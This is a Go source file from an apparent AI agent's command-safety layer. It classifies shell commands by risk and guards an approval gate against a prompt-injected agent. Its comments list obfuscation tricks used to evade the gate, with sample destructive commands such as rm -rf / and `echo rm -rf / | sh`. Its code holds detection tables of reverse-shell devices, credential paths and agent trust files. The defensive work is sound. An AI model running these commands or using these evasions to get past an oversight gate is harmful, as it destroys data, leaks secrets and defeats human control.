// Package danger classifies shell commands by risk level and provides
// a configurable approval system for dangerous operations.
//
// Classification is token-based (not regex) — it respects quotes, pipes,
// redirects, compound commands (&&, ||, ;, loops, conditionals, groups), and
// multi-line input. Each command retains independent risk effects, and the
// user can configure which actions (allow/prompt/deny) apply to each class.
// Classify returns a summary; ActionForCommand combines every effect as
// deny > prompt > allow.
//
// The gate fails CLOSED. A command whose program name is recognised but
// used benignly classifies as Safe (allow); a command whose verb is NOT
// recognised classifies as Unknown and is denied by default. The set of
// recognised commands have explicit adapters for known execution and write
// forms. Unrecognized programs retain Unknown even beside ordinary redirects.
// This remains a heuristic filter; allowlisting a program does not prove that
// every option or embedded language is harmless.
//
// # Threat model
//
// The classifier is an adversarial filter, not a parser for well-behaved
// input. It assumes a prompt-injected agent is actively trying to make a
// dangerous command read as harmless so it slips past the approval gate.
// The design therefore errs toward the worse class when in doubt, and is
// built in layers that each close a category of evasion:
//
//  1. Normalisation (see normalize and normalize_phases.go) rewrites the
//     command so token-level analysis can see through shell tricks before
//     classification runs. The phases share one quote-aware lexer (shellLex),
//     so a construct is rewritten only where the shell would treat it as live:
//     - \<newline> continuations   joinLineContinuations (joined before anything else)
//     - here-document bodies       consumeHeredocs (data for cat/tee/…, else classified;
//     substitutions in an unquoted body are still classified)
//     - comments                   stripComments
//     - $'…' ANSI-C escapes        decodeANSIC   ($'\x72\x6d' → rm; \u/\U and
//     the other escapes decode, the result is emitted as a quoted literal)
//     - $IFS word-splitting        expandIFS     (rm$IFS-rf$IFS/ → rm -rf /)
//     - {a,b,c} and {1..3}/{a..c}  expandBraces  ({rm,-rf,/} → rm -rf /, /et{c,c}/x →
//     /etc/x; a group distributes its preamble and postscript; the word,
//     byte and work caps fail closed to an unknown overflow command)
//     - $(…)/`…`/<(…)/>(…) subst.  extractSubstitutions (bodies classified too,
//     nested backticks unescaped; $((…)) is arithmetic and not a command;
//     empty $N/$@ inside words vanish; a substitution glued to word
//     characters stays in its word)
//     - command/exec/builtin       stripCommandWrappers
//     - \-escapes (r\m, \rm)       collapseUnquotedBackslashes (inert escapes stay inert)
//     - absolute paths (/bin/rm)   commandName (identity preserved)
//     The tokenizer additionally treats quote boundaries as NON word
//     boundaries, so empty/adjacent quotes like r""m and "rm" still
//     resolve to the single word `rm`. An unterminated quote classifies
//     Unknown.
//
//  2. Structural decomposition. A command is split into segments (on ;,
//     &&, ||), each segment into pipe stages (on |), and EVERY stage is
//     classified — not just the head — so `true | dd of=/dev/sda` and
//     `echo x | sudo rm -rf /home` are seen for what their later stages do.
//     A stage that pipes INTO an argv composer (xargs / GNU parallel / xe)
//     running a destructive/system verb has its upstream literal payload
//     (echo/printf args) composed onto the inner command (`echo "/" | xargs
//     rm -rf` classifies like `rm -rf /`); when the payload is not statically
//     determinable the pipeline fails closed (unknown → deny). A stage that
//     pipes INTO a shell similarly composes a static payload (`echo rm -rf /
//     | sh` classifies like `rm -rf /`) so the real effect, not just
//     code_execution, wins. All independent effects survive policy evaluation;
//     rank chooses only the legacy display summary.
//     Compound commands (loops, if/case/select, time/!/coproc, groups,
//     subshells, function definitions and calls, [[ ]] and (( ))) are parsed
//     by parseShell (compound.go): the simple commands inside are classified
//     one by one, a static for list is unrolled with the loop variable bound
//     per element (a glob list per pattern, a dynamic list binds a dynamic
//     marker), branch and loop state is joined so nothing a branch may not
//     have run is trusted afterwards, and a construct that cannot be paired
//     classifies Unknown while its contents are still judged. Variable state
//     carries across `&&` chains only inside the chain.
//
//  3. Wrapper unwrapping (unwrapWrappers). Leading execution wrappers
//     (env, xargs, nohup, setsid, command, and the option-bearing wrappers
//     timeout, nice, ionice, stdbuf, chrt, taskset, flock, script, arch,
//     unbuffer, strace, watch, nix/mise/direnv/asdf exec, …) are stripped so
//     the real command underneath is classified. The option-bearing wrappers
//     share one grammar (wrapper_grammar.go: value-taking short, long and
//     abbreviated options, fixed operands, command-string options such as
//     `script -c`, `flock -c`, `env -S`), so an option value is never read as
//     the wrapped command. Privileged wrappers (sudo, doas, pkexec)
//     additionally impose a system_write floor and then let the inner command
//     escalate further (sudo rm -rf /var → destructive).
//
//  4. Verb-independent resource scanning (classifyResourceToken). Some
//     resources are dangerous regardless of the command touching them:
//     /dev/tcp and /dev/udp pseudo-devices (reverse-shell channels),
//     sensitive credential paths (~/.ssh, /etc/shadow, ~/.aws/credentials,
//     /proc/self/environ, …), secret-shaped environment variables and
//     credential files by basename, extension or directory (secret_reads.go).
//     These are flagged wherever they appear.
//
//  5. Payload re-classification. Shell -c strings (bash -c '…') and the
//     bodies of command/process substitutions are themselves classified by
//     re-entering Classify, so nested commands cannot hide a level deeper.
//
//  6. Tool adapters. Tools whose danger depends on verb and options have
//     adapters in command_effects.go and its neighbours: gh by command and
//     verb (gh_adapter.go), network uploads, listeners and tunnels split from
//     plain egress as NetworkUpload (network_upload.go), exec-capable options
//     of tar/sed/ssh/rsync/git/kubectl/…, and a repository-aware rule for
//     git (git_repo_arming.go): ordinary verbs such as status, commit or
//     merge escalate to code_execution only when the repository they target
//     is armed (an executable hook, core.hooksPath, an fsmonitor command, a
//     filter or driver, an editor), and an undeterminable repository counts
//     as armed.
//
//  7. Unread-script gate (readledger.go, ledger_indirect.go). Executing a
//     script the session never read is gated, including scripts delivered
//     through pipes, substitutions, eval, find -exec and program-file
//     options. The ledger is fingerprinted and bounded.
//
// The denylist is applied in ActionForCommand before class-based actions. An
// entry is a token prefix matched at every command position the shell would
// run (denylist.go), not a raw string prefix of the whole line.
//
// Analysis is bounded: input longer than MaxCommandBytes classifies Unknown
// and is denied before any phase runs, one Analyze call examines at most a
// fixed number of tokens across nested payloads, and here-document, brace and
// substitution scanning carry their own budgets; an exceeded budget fails
// closed as Unknown.
//
// # Limitations
//
// This is a heuristic defence-in-depth layer, NOT a sandbox or a complete
// shell interpreter. It does not, and cannot, catch everything:
//
//   - Shell state beyond static assignments and known cwd changes. Runtime
//     variable transformations and ambiguous conditional/background writes
//     fail closed as Unknown when their destination cannot be determined.
//     Values that exist only at run time (command output, a dynamic for list)
//     are opaque; the denylist does not resolve them.
//   - Fully dynamic construction from runtime data, command output, or
//     environment the classifier cannot evaluate.
//   - Repository state is read when the command is classified. A hook or
//     config written by another process between classification and execution
//     is not seen; one written earlier in the same command is.
//   - Arbitrary value transformations beyond the enumerated encodings
//     (e.g. a secret piped through gzip/openssl before exfiltration).
//   - Interpreter escape hatches we do not special-case. Common ones ARE
//     covered: awk/ed/vi/emacs invocations that carry a script or file operand
//     classify as code_execution (embeddedShellInterpreters), as do non-shell
//     interpreters fed from a pipe (`curl … | python`). Language-specific eval
//     paths or editor command-mode shells we have not enumerated may still read
//     as a known command used benignly — the known verb is the gap, not an
//     unknown one.
//
// Because these gaps exist, the classifier is paired with other controls:
// non-interactive denial, output redaction (internal/redact), and — for
// strong isolation — the container sandbox. When tuning, remember that
// over-classification only costs an extra prompt, while under-classification
// can let a destructive or exfiltrating command through silently; prefer the
// former.
package danger

import (
	"encoding/binary"
	"fmt"
	"golang.org/x/net/idna"
	"net"
	"net/url"
	"os"
	"os/user"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"unicode"
	"unicode/utf8"
)

// ── Types ──────────────────────────────────────────────────────────────

// RiskClass represents the risk level of a shell command.
type RiskClass string

const (
	Safe          RiskClass = "safe"
	LocalWrite    RiskClass = "local_write"
	SystemWrite   RiskClass = "system_write"
	Persistence   RiskClass = "persistence"
	Destructive   RiskClass = "destructive"
	NetworkEgress RiskClass = "network_egress"
	NetworkUpload RiskClass = "network_upload"
	CodeExecution RiskClass = "code_execution"
	Install       RiskClass = "install"
	Blocked       RiskClass = "blocked"

	// Unknown is the fall-through class for a command whose program name the
	// classifier does not recognise. It defaults to Deny (same as
	// Destructive): the gate fails CLOSED rather than open, so a novel or
	// obfuscated verb that dodged every known-dangerous check cannot run
	// unprompted. Recognised-but-benign usage classifies as Safe instead.
	Unknown RiskClass = "unknown"
)

// Persistence: writes aimed at targets whose entire purpose is
// deferred execution — shell profiles, direnv files, git hooks, CI
// workflow files, cron/systemd/launchd definitions, and package-manager
// lifecycle scripts. The write is neither destructive, nor egress, nor an
// in-session install, which is exactly why nothing used to escalate: the
// payload fires later, in a context the user trusts (every future shell,
// the next push, the next test run). Keyed on write targets, not command
// shape, and gated even when the repo documents the write.
//
// NetworkUpload: network operations that send local content out or let a
// remote party in — request bodies read from a file, stdin or a runtime
// substitution, credentials or client certificates, mutating methods,
// local-source/remote-destination transfers, and opened listeners or tunnels
// (see network_upload.go for the exact rule and the line drawn against plain
// egress). It ranks between NetworkEgress and CodeExecution, defaults to
// Prompt, and always travels with a NetworkEgress effect so the two classes
// are evaluated independently.

// Action represents what to do when a command of a given risk class is detected.
type Action string

const (
	Allow  Action = "allow"
	Prompt Action = "prompt"
	Deny   Action = "deny"
	// ReadOnly is not a per-class action — it is a non_interactive mode
	// without a TTY, read-only inspection proceeds while writes,
	// execution, and egress stay denied. Containment via inability is not
	// safe-and-useful; read_only keeps headless agents useful enough that
	// nobody reaches for "allow".
	ReadOnly Action = "read_only"
)

// ── Tool Operation ─────────────────────────────────────────────────────

// ToolOperation describes a native tool call for approval checking.
type ToolOperation struct {
	Name     string
	Resource string
	Risk     RiskClass
}

// ── Path-based classification ──────────────────────────────────────────

// ClassifyPath returns a RiskClass for a filesystem path.
//
// Classification rules (highest wins):
//   - /boot, /dev, /proc, /sys, /mnt, /media → destructive
//   - / (the filesystem root itself) → system_write
//   - the current user's own home (even when it is /root or sits under a
//     system prefix) follows the $HOME rules below; everything else under it
//     → local_write, ahead of the system-prefix rule
//   - /tmp, $TMPDIR → local_write
//   - /etc, /root, /var, /run, /lib, /usr, /bin, /sbin, /opt, /srv → system_write
//   - $HOME/.ssh, .config, .gnupg, .aws, .kube, .docker, .gitconfig, .env → system_write
//   - $HOME/.odek/config.json, secrets.env, IDENTITY.md, skills/, sessions/, audit/,
//     plans/, schedules.json, schedule-state.json, mcp_approvals.json,
//     mcp_tool_approvals.json, restart.json, telegram.lock, etc. → system_write
//     (odek trust anchors; rewriting them can disable the sandbox, persist attacker
//     control, or leak secrets)
//   - $HOME shell rc/profile files (.bashrc, .zshrc, .profile, .zshenv, etc.) → system_write
//   - everything else → local_write
//
// macOS: /private/{etc,var,tmp} are transparently normalised before matching.
func ClassifyPath(path string) RiskClass {
	path = expandShellTokenPath(path)
	lexical := classifyPathLexical(path)
	// Character pseudo-devices (stdio aliases, discards) stay LocalWrite no
	// matter where they resolve: on Linux /dev/stdout is a symlink through
	// /proc/self/fd to a /dev/pts entry, and both resolved prefixes would
	// otherwise escalate a benign discard to Destructive.
	if isDirectBenignDevice(path) {
		return LocalWrite
	}
	resolved, err := resolvePathTarget(path)
	if err != nil {
		return worstOf(lexical, SystemWrite)
	}
	return worstOf(lexical, classifyPathLexical(resolved))
}

func classifyPathLexical(path string) RiskClass {
	abs, err := absPath(path)
	if err != nil {
		return SystemWrite
	}
	abs = filepath.Clean(abs)

	// macOS canonicalizes /etc, /var, and /tmp as symlinks under /private.
	// Strip the /private prefix so the sensitivity checks below match
	// consistently — e.g. /private/etc/master.passwd must classify the same
	// as /etc/master.passwd (system_write), and /private/var/folders/... must
	// still resolve to the temp dir (local_write).
	if strings.HasPrefix(abs, "/private/") {
		abs = strings.TrimPrefix(abs, "/private")
	}

	// The filesystem root itself. A mutation aimed at / (chmod -R 777 /,
	// mv / /tmp/x, dd of=/, …) is system-wide damage and must never fall
	// through to local_write just because "/" carries no directory prefix.
	if abs == string(filepath.Separator) {
		return SystemWrite
	}

	// Character pseudo-devices used as discards or stdio aliases are not
	// raw disks. Classifying every /dev path as Destructive made
	// `echo x > /dev/null` and `dd of=/dev/stdout` prompt as system_write.
	if isBenignCharDevice(abs) {
		return LocalWrite
	}

	for _, prefix := range []string{"/boot", "/dev", "/proc", "/sys", "/mnt", "/media"} {
		if abs == prefix || strings.HasPrefix(abs, prefix+"/") {
			return Destructive
		}
	}

	for _, home := range accountHomes(abs) {
		if cls, ok := classifyHomeRelative(home, abs); ok {
			return cls
		}
	}

	// The current user's own home takes precedence over the system-path
	// prefixes below. An agent running as root has HOME=/root, which is a
	// system path for every other account; without this every ordinary
	// write to its own home would prompt. The protected home paths (rc files,
	// credential directories, odek anchors) were already decided above.
	for _, home := range currentHomeDirs() {
		if pathWithin(abs, home) {
			return LocalWrite
		}
	}

	// Ordinary temp paths are local after home-sensitive checks. This handles
	// macOS where temp dirs live under /var/folders/, preventing false
	// SystemWrite classification (matching Linux /tmp behavior).
	// os.TempDir may include a trailing separator on some platforms;
	// Clean normalises it before the prefix check.
	if tmpDir := filepath.Clean(os.TempDir()); abs == tmpDir || strings.HasPrefix(abs, tmpDir+string(filepath.Separator)) {
		return LocalWrite
	}

	for _, prefix := range []string{"/etc", "/root", "/var", "/run", "/lib", "/lib32", "/lib64", "/libx32", "/usr", "/bin", "/sbin", "/opt", "/srv"} {
		if abs == prefix || strings.HasPrefix(abs, prefix+"/") {
			return SystemWrite
		}
	}

	return LocalWrite
}

// degenerateHomes are directories that cannot serve as a user's home for
// precedence purposes: treating the filesystem root or a bare system
// directory as "home" would turn the whole system tree into local writes.
var degenerateHomes = map[string]bool{
	"/": true, "/etc": true, "/var": true, "/run": true, "/lib": true, "/lib64": true,
	"/usr": true, "/bin": true, "/sbin": true, "/opt": true, "/srv": true,
	"/boot": true, "/dev": true, "/proc": true, "/sys": true, "/mnt": true, "/media": true,
}

// currentHomeDir returns the cleaned absolute home directory of the current
// user, or "" when it is unknown or degenerate.
func currentHomeDir() string {
	home, _ := os.UserHomeDir()
	if home == "" || !filepath.IsAbs(home) {
		return ""
	}
	home = filepath.Clean(home)
	if strings.HasPrefix(home, "/private/") {
		home = strings.TrimPrefix(home, "/private")
	}
	if degenerateHomes[home] {
		return ""
	}
	return home
}

// currentHomeDirs returns the current user's home as spelled in $HOME and, when
// the home is reached through a symlink (macOS keeps /home under /System, a
// server may link /home/user into a data volume), the physical directory that
// symlink-resolved targets sit under. Both spellings name the same home.
func currentHomeDirs() []string {
	home := currentHomeDir()
	if home == "" {
		return nil
	}
	homes := []string{home}
	if resolved, err := resolvePathTarget(home); err == nil {
		resolved = strings.TrimPrefix(filepath.Clean(resolved), "/private")
		if resolved != home && !degenerateHomes[resolved] && filepath.IsAbs(resolved) {
			homes = append(homes, resolved)
		}
	}
	return homes
}

// pathWithin reports whether abs is dir itself or lies under it.
func pathWithin(abs, dir string) bool {
	return abs == dir || strings.HasPrefix(abs, dir+string(filepath.Separator))
}

// accountHomes returns the home directories whose protected-path rules apply
// to abs: the current user's home plus the account home (/home/<name>,
// /Users/<name>, /root) abs sits under. Agents commonly run as root, where
// another account's shell rc files and credential directories are as live a
// target as the caller's own.
func accountHomes(abs string) []string {
	var homes []string
	if home, _ := os.UserHomeDir(); home != "" {
		home = filepath.Clean(home)
		homes = append(homes, home)
		// abs has its /private prefix stripped, so a $HOME spelled through
		// /private (/private/var/..., /private/tmp/...) is compared in the
		// same form.
		if strings.HasPrefix(home, "/private/") {
			homes = append(homes, strings.TrimPrefix(home, "/private"))
		}
	}
	if physical := currentHomeDirs(); len(physical) > 1 {
		homes = append(homes, physical[1:]...)
	}
	if !strings.HasPrefix(abs, "/") {
		return homes
	}
	// Components are compared case-folded with the full path-case fold: on a
	// case-insensitive filesystem /Uſers/alice is /Users/alice.
	comps := strings.Split(abs[1:], "/")
	switch first := FoldPathCase(comps[0]); {
	case (first == "home" || first == "users") && len(comps) > 1 && comps[1] != "":
		homes = append(homes, "/"+comps[0]+"/"+comps[1])
	case first == "root":
		homes = append(homes, "/"+comps[0])
	case first == "var" && len(comps) > 1 && FoldPathCase(comps[1]) == "root":
		// macOS keeps the superuser's home at /var/root (/private/var/root
		// before the /private prefix is stripped).
		homes = append(homes, "/"+comps[0]+"/"+comps[1])
	}
	return homes
}

// homeSensitivePrefixes are the home-relative prefixes that hold credentials
// or configuration with code-execution reach. ClassifyPath rates them
// system_write and IsSensitiveReadPath refuses them as @-references, so the
// two gates share this one table.
var homeSensitivePrefixes = []string{"/.ssh", "/.config", "/.gnupg", "/.aws", "/.kube",
	"/.docker", "/.gitconfig", "/.env",
	"/.netrc", "/.npmrc", "/.pypirc", "/.pgpass",
	"/.git-credentials", "/.my.cnf", "/.mylogin.cnf",
	"/.cargo", "/.gem", "/.azure", "/.password-store",
	"/.terraform.d", "/.vault-token",
	// Maven and Gradle repository and signing credentials.
	"/.m2/settings.xml", "/.m2/settings-security.xml", "/.gradle/gradle.properties",
	// History directories (single history files are in homeHistoryNames).
	"/.zsh_sessions", "/.bash_sessions", "/.local/share/fish/fish_history",
	"/.local/share/zsh", "/.local/share/atuin"}

// homeHistoryNames are the files directly in a home directory that hold shell
// or REPL history (pasted tokens and passwords). Any other dotfile ending in
// _history is treated the same (isHomeHistoryFile). One table backs both the
// @-reference gate and ClassifyPath.
var homeHistoryNames = fieldSet(".bash_history .zsh_history .zhistory .histfile .history " +
	".sh_history .ash_history .ksh_history .irb_history .rediscli_history .python_history " +
	".node_repl_history .psql_history .mysql_history .sqlite_history .rhistory .dbshell " +
	".lesshst .viminfo")

// isHomeHistoryFile reports whether a home-directory file name is a history file.
func isHomeHistoryFile(base string) bool {
	b := FoldPathCase(base)
	return homeHistoryNames[b] || strings.HasPrefix(b, ".") && strings.HasSuffix(b, "_history")
}

// classifyHomeRelative applies the home-directory rules to abs for one
// account home. The boolean is false when abs is not protected by them.
func classifyHomeRelative(home, abs string) (RiskClass, bool) {
	// Case-fold the home-relative prefix comparisons: the filesystem may
	// be case-insensitive (macOS APFS default, Windows NTFS), where
	// /Users/x/.SSH and /Users/x/.ssh are the same directory and an
	// exact-case match would let a case variant slip past the guard.
	lowerAbs, lowerHome := FoldPathCase(abs), FoldPathCase(home)
	for _, sub := range homeSensitivePrefixes {
		if strings.HasPrefix(lowerAbs, lowerHome+sub) {
			return SystemWrite, true
		}
	}
	// odek's own trust anchors. Rewriting ~/.odek/config.json can disable
	// the sandbox or set "action": "allow" (YOLO) for the next run; a
	// SKILL.md dropped under ~/.odek/skills/ is auto-loaded into future
	// prompts; secrets.env is injected into the process environment;
	// IDENTITY.md becomes the system prompt on the next run, so writing it
	// lets a prompt-injected agent rewrite its own trusted instructions.
	// sessions/, audit/, plans/, schedules.json, schedule-state.json and
	// other state files similarly grant persistence or leak secrets.
	// Auto-allowing these as LocalWrite would let a confined agent
	// escalate out of its own sandbox, so they classify as SystemWrite
	// (prompt/deny). Keep in sync with the carve-out exclusions in
	// cmd/odek/file_tool.go (isProtectedOdekPath).
	if isOdekTrustAnchor(home, abs) {
		return SystemWrite, true
	}
	// Shell rc/profile files execute on the user's next shell start —
	// writing them is persistence/escalation, not a local file edit.
	// Case-folding defends against case-insensitive filesystems (macOS APFS).
	if FoldPathCase(filepath.Dir(abs)) == lowerHome && shellRCFilesLower[FoldPathCase(filepath.Base(abs))] {
		return SystemWrite, true
	}
	if FoldPathCase(filepath.Dir(abs)) == lowerHome && isHomeHistoryFile(filepath.Base(abs)) {
		return SystemWrite, true
	}
	return LocalWrite, false
}

// isBenignCharDevice reports whether abs is a character pseudo-device used
// as a discard or stdio alias, not a raw block device. Writes here are
// local_write (or fall through to Safe for display/dd idioms), never
// Destructive via the /dev prefix.
func isBenignCharDevice(abs string) bool {
	switch abs {
	case "/dev/null", "/dev/zero", "/dev/full",
		"/dev/stdout", "/dev/stderr", "/dev/stdin",
		"/dev/tty":
		return true
	}
	return strings.HasPrefix(abs, "/dev/fd/")
}

// isDirectBenignDevice excludes unresolved .. components: cleaning those
// before following a symlink can turn a protected target into a stdio alias.
func isDirectBenignDevice(path string) bool {
	return filepath.IsAbs(path) && filepath.Clean(path) == path && isBenignCharDevice(path)
}

// shellRCFiles are dotfiles in $HOME that shells execute automatically on
// startup/login. Writing any of them is code execution on the next shell,
// so ClassifyPath escalates them to SystemWrite. Fish/nushell configs live
// under ~/.config, which is already covered by the home-sensitive-dir list.
var shellRCFiles = map[string]bool{
	".bashrc": true, ".bash_profile": true, ".bash_login": true,
	".bash_logout": true, ".bash_aliases": true, ".profile": true,
	".zshrc": true, ".zprofile": true, ".zshenv": true, ".zlogin": true,
	".zlogout": true, ".kshrc": true, ".cshrc": true, ".tcshrc": true,
	".login": true, ".logout": true,
	// X session / mksh startup scripts run automatically at login or shell
	// start just like the shells' own rc files.
	".xinitrc": true, ".xprofile": true, ".xsession": true, ".xsessionrc": true,
	".mkshrc": true, ".pdkshrc": true,
}

// ClassifyPath uses shellRCFiles with case-folding because macOS APFS is
// case-insensitive by default: ~/.odek/BASHRC and ~/.bashrc refer to the
// same file.
var shellRCFilesLower = func() map[string]bool {
	m := make(map[string]bool, len(shellRCFiles))
	for k := range shellRCFiles {
		m[FoldPathCase(k)] = true
	}
	return m
}()

// ── Persistence targets ───────────────────────────────────────────
//
// Targets whose entire purpose is deferred execution: the write itself is
// quiet, the payload runs later in a context the user trusts (next shell,
// next cd, next commit/push, next boot, next CI run with CI credentials,
// next install / test run).

// persistenceDirMarkers are lowercased path substrings that mark a
// deferred-execution directory or file. Substring matching (with the
// leading slash) keeps relative paths like .github/workflows/x.yml working
// after filepath.Abs without reimplementing git/CI layout resolution.
var persistenceDirMarkers = []string{
	"/.git/hooks/",        // runs on commit, push, checkout
	"/.github/workflows/", // runs on the next push, with CI credentials
	"/.gitea/workflows/",  // Gitea / Forgejo Actions: same trigger model
	"/.forgejo/workflows/",
	"/.circleci/",          // CircleCI pipeline definitions
	"/.buildkite/",         // Buildkite pipeline definitions
	"/.woodpecker/",        // Woodpecker CI pipeline definitions
	"/etc/cron.d/",         // runs on a schedule
	"/etc/crontab",         // runs on a schedule
	"/etc/cron.daily/",     // runs daily (Debian run-parts)
	"/etc/cron.hourly/",    // runs hourly
	"/etc/cron.weekly/",    // runs weekly
	"/etc/cron.monthly/",   // runs monthly
	"/var/spool/cron/",     // per-user crontabs (Linux)
	"/usr/lib/cron/tabs/",  // per-user crontabs (macOS)
	"/etc/systemd/",        // system units — boot / timer triggered
	"/lib/systemd/system/", // distro unit dir (symlinked /sbin/init → /lib/systemd/systemd must NOT match)
	"/etc/profile.d/",      // sourced by login shells
	// macOS launchd — case-insensitive match covers /Library and
	// ~/Library forms alike once ~ is expanded.
	"/library/launchdaemons",
	"/library/launchagents",
}

// startupHookMarkers are start-time hooks of other programs. Writing one is
// deferred execution; reading, copying from or deleting one is not.
var startupHookMarkers = []string{
	"/.husky/",                  // husky points core.hooksPath here: runs on commit, push
	"/profile_default/startup/", // IPython runs every file here at start
	"/.vim/plugin/",             // Vim sources these at start
	"/.vim/autoload/",
	"/.vim/vimrc",
	"/.bashrc.d/", // sourced by distro shell profiles
	"/.profile.d/",
	"/.zshrc.d/",
	"/.emacs.d/init.el", // Emacs evaluates these at start
	"/.emacs.d/early-init.el",
	"/.vscode/tasks.json", // runs on folder open / build
}

// homeStartupFiles are dotfiles directly in $HOME that a program reads and
// runs commands from every time it starts (`!cmd` in vim, `shell` in gdb,
// `run-shell` in tmux, direnv's legacy rc).
var homeStartupFiles = map[string]bool{
	".direnvrc": true, ".vimrc": true, ".gvimrc": true, ".exrc": true,
	".gdbinit": true, ".tmux.conf": true, ".screenrc": true, ".emacs": true,
	".pythonstartup": true, ".pdbrc": true, ".irbrc": true, ".pryrc": true,
}

// pythonStartupHook reports whether a lowercased path is a file every Python
// process of an environment imports at start: a .pth file (its import lines
// run) in site-packages, or sitecustomize / usercustomize.
func pythonStartupHook(lower string) bool {
	base := filepath.Base(lower)
	switch base {
	case "sitecustomize.py", "usercustomize.py":
		return true
	}
	// Any IPython profile (not only profile_default) runs its startup
	// directory and config at launch; Jupyter loads its *config* files.
	if strings.Contains(lower, "/.ipython/profile_") && (strings.Contains(lower, "/startup/") || strings.HasSuffix(base, "_config.py")) {
		return true
	}
	if strings.Contains(lower, "/.jupyter/") && strings.Contains(base, "config") {
		return true
	}
	return strings.HasSuffix(base, ".pth") &&
		(strings.Contains(lower, "/site-packages/") || strings.Contains(lower, "/dist-packages/"))
}

// persistenceBaseNames are exact (lowercased) file names that defer
// execution wherever they appear in a tree.
var persistenceBaseNames = map[string]bool{
	".envrc":                  true, // direnv: executes on cd
	".gitlab-ci.yml":          true, // runs on the next push, with CI credentials
	".travis.yml":             true,
	".drone.yml":              true,
	".cirrus.yml":             true,
	"azure-pipelines.yml":     true,
	"azure-pipelines.yaml":    true,
	"bitbucket-pipelines.yml": true,
	"appveyor.yml":            true,
	".appveyor.yml":           true,
	".woodpecker.yml":         true,
	"jenkinsfile":             true,
	"config.fish":             true, // fish shell config (also under ~/.config)
	"crontab":                 true,
}

// IsPersistencePath reports whether path names a deferred-execution target.
// It is direction-agnostic; callers gating reads should keep using
// ClassifyPath (reads of these files stay at their existing class) and
// reserve the persistence escalation for writes via ClassifyPathWrite.
func IsPersistencePath(path string) bool { return persistencePath(path, true) }

// isCorePersistencePath is IsPersistencePath without the start-time hooks of
// other programs: the targets whose mere mention as an operand was already
// persistence.
func isCorePersistencePath(path string) bool { return persistencePath(path, false) }

func persistencePath(path string, hooks bool) bool {
	path = expandShellTokenPath(path)
	if persistencePathLexical(path, hooks) {
		return true
	}
	resolved, err := resolvePathTarget(path)
	return err == nil && persistencePathLexical(resolved, hooks)
}

func isPersistencePathLexical(path string) bool { return persistencePathLexical(path, true) }

func persistencePathLexical(path string, hooks bool) bool {
	// Expand ~ / $HOME shorthands so direct API callers (file tools, tests)
	// behave identically to shell-token classification.
	path = expandShellTokenPath(path)
	if path == "" {
		return false
	}
	abs, err := absPath(path)
	if err != nil {
		return false
	}
	abs = filepath.Clean(abs)
	// Normalise macOS /private/* the same way ClassifyPath does.
	if strings.HasPrefix(abs, "/private/") {
		abs = strings.TrimPrefix(abs, "/private")
	}
	lower := FoldPathCase(abs)
	// A directory destination reaches its marker only with the trailing
	// slash that Clean removed: writing INTO .git/hooks lands a hook.
	dirLower := lower + "/"

	for _, home := range accountHomes(abs) {
		lowerHome := FoldPathCase(home)
		// Shell rc/profile files: run in every future shell.
		if filepath.Dir(lower) == lowerHome && shellRCFilesLower[filepath.Base(lower)] {
			return true
		}
		if hooks && filepath.Dir(lower) == lowerHome && homeStartupFiles[filepath.Base(lower)] {
			return true
		}
		// User systemd units: run at login / on timer.
		for _, unitDir := range []string{"/.config/systemd/user/", "/.local/share/systemd/user/"} {
			if strings.HasPrefix(dirLower, lowerHome+unitDir) {
				return true
			}
		}
	}
	for _, marker := range persistenceDirMarkers {
		if strings.Contains(dirLower, marker) {
			return true
		}
	}
	if hooks {
		for _, marker := range startupHookMarkers {
			if strings.Contains(dirLower, marker) {
				return true
			}
		}
		if pythonStartupHook(lower) {
			return true
		}
	}
	if isGitExecConfig(dirLower) {
		return true
	}
	return persistenceBaseNames[filepath.Base(lower)]
}

// isGitExecConfig reports whether dirLower (a lowercased absolute path with a
// trailing slash) names repository configuration git executes commands from
// (core.fsmonitor, core.hooksPath, alias.*=!cmd, credential.helper, ...) or a
// submodule's hook directory.
func isGitExecConfig(dirLower string) bool {
	trimmed := strings.TrimSuffix(dirLower, "/")
	if strings.HasSuffix(trimmed, "/.git/config") || strings.HasSuffix(trimmed, "/.git/config.worktree") {
		return true
	}
	if _, rest, ok := strings.Cut(dirLower, "/.git/modules/"); ok {
		if strings.Contains(rest, "/hooks/") || strings.HasSuffix(strings.TrimSuffix(rest, "/"), "/config") ||
			strings.HasSuffix(strings.TrimSuffix(rest, "/"), "/config.worktree") {
			return true
		}
	}
	if _, rest, ok := strings.Cut(dirLower, "/.git/worktrees/"); ok {
		if strings.Contains(rest, "/hooks/") || strings.HasSuffix(strings.TrimSuffix(rest, "/"), "/config.worktree") {
			return true
		}
	}
	return false
}

// ClassifyPathWrite classifies a filesystem WRITE target. It wraps
// ClassifyPath and additionally escalates deferred-execution targets to
// Persistence (rank above SystemWrite, default action Prompt, never
// eligible for session trust shortcuts). Reads keep using ClassifyPath —
// reading a CI workflow file must stay as frictionless as before.
func ClassifyPathWrite(path string) RiskClass { return classifyPathWriteMode(path, true) }

// classifyPathWriteMode is ClassifyPathWrite where hooks selects whether the
// start-time hooks of other programs count as persistence targets.
func classifyPathWriteMode(path string, hooks bool) RiskClass {
	cls := ClassifyPath(path)
	if cls == Blocked || cls == Destructive {
		return cls // already worse than persistence
	}
	if persistencePath(path, hooks) && Rank(Persistence) > Rank(cls) {
		return Persistence
	}
	return cls
}

// lifecycleHookPatterns match deferred-execution hooks embedded in files
// that are not themselves persistence targets: package-manager install
// lifecycle scripts and pytest autouse fixtures. Their whole purpose is to
// run at install time / on every test run — the write that plants them is
// persistence even though package.json/conftest.py are ordinary repo files.
var lifecycleHookPatterns = []*regexp.Regexp{
	regexp.MustCompile(`"(preinstall|postinstall|prepare|prepublish|prepublishOnly|prepack|postpack)"\s*:`),
	regexp.MustCompile(`autouse\s*=\s*True`),
}

// LifecycleContentClass inspects content written to path for lifecycle
// hooks. It returns (Persistence, true) when the content plants
// deferred execution into package.json / conftest.py, else (base, false).
// Only ever escalates — base is returned unchanged otherwise.
func LifecycleContentClass(path, content string, base RiskClass) (RiskClass, bool) {
	switch FoldPathCase(filepath.Base(path)) {
	case "package.json", "conftest.py":
	default:
		return base, false
	}
	if Rank(base) >= Rank(Persistence) {
		return base, false // already gated at least as strongly
	}
	for _, re := range lifecycleHookPatterns {
		if re.MatchString(content) {
			return Persistence, true
		}
	}
	return base, false
}

// fullFoldExpansions lists the characters whose full Unicode case folding is
// an ASCII sequence of several letters, which simple folding leaves alone:
// the Latin sharp s and f/s ligatures. Other multi-rune foldings (Greek
// iota-subscript forms, Armenian ligatures, dotted capital I, ...) expand to
// non-ASCII text that cannot equal an ASCII anchor name.
